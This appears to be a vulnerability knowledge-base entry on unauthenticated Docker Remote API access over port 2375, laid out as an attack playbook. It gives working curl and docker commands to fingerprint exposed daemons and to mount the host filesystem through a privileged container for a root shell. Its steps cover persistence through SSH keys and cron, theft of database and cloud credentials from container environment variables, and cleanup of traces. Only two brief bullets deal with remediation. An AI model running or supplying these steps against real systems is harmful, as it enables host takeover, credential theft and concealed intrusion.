---
title: Docker Remote API Unauthorized Access (Direct Host Takeover)
cve: No CVE (configuration flaw)
severity: critical
cvss: 9.8
product: Docker Engine
versions: Any (2375 exposed)
ports: 2375, 2376
keywords: docker, api, 2375, privileged, escape
verified: false
sources: Compiled from public materials (business logic / implementation / configuration flaw class, no CVE; see references at end)
---

## Fingerprinting

```bash
curl -s http://target:2375/version
curl -s http://target:2375/containers/json
```

A JSON response indicates unauthorized access.

## Prerequisites

- Port 2375 reachable in plaintext (common on CI machines, Jenkins agents, K8s nodes).

## PoC

```bash
docker -H tcp://target:2375 ps

# Mount the host root filesystem for full-disk access
docker -H tcp://target:2375 run -it --rm --privileged \
  -v /:/host alpine chroot /host sh
```

## Exploitation Steps

1. Use `curl /version` and `/containers/json` to confirm unauthorized access; check `/images/json` for existing images (saves pulling one).
2. Use `-v /:/host` + `chroot` to get the host filesystem; `-v /var/run/docker.sock:/x` gives further control.
3. Establish persistence: write to the host's `/root/.ssh/authorized_keys`, `/etc/cron.d/`; or `docker exec` directly into business containers to modify code.
4. Harvest data: `/containers/json` lists business containers → `docker exec` → environment variables often contain DB/cloud credentials.
5. Cleanup: delete the containers you created (`docker rm -f`); don't leave traces like `alpine`.

## Remediation and Mitigation

- Bind 2375 to 127.0.0.1 only; expose only 2376 + TLS mutual authentication externally.
- Detection: unusual `docker run --privileged` activity in `/var/log/docker.log` or auditd.

## References

- Docker official documentation, "Protect the Docker daemon socket".
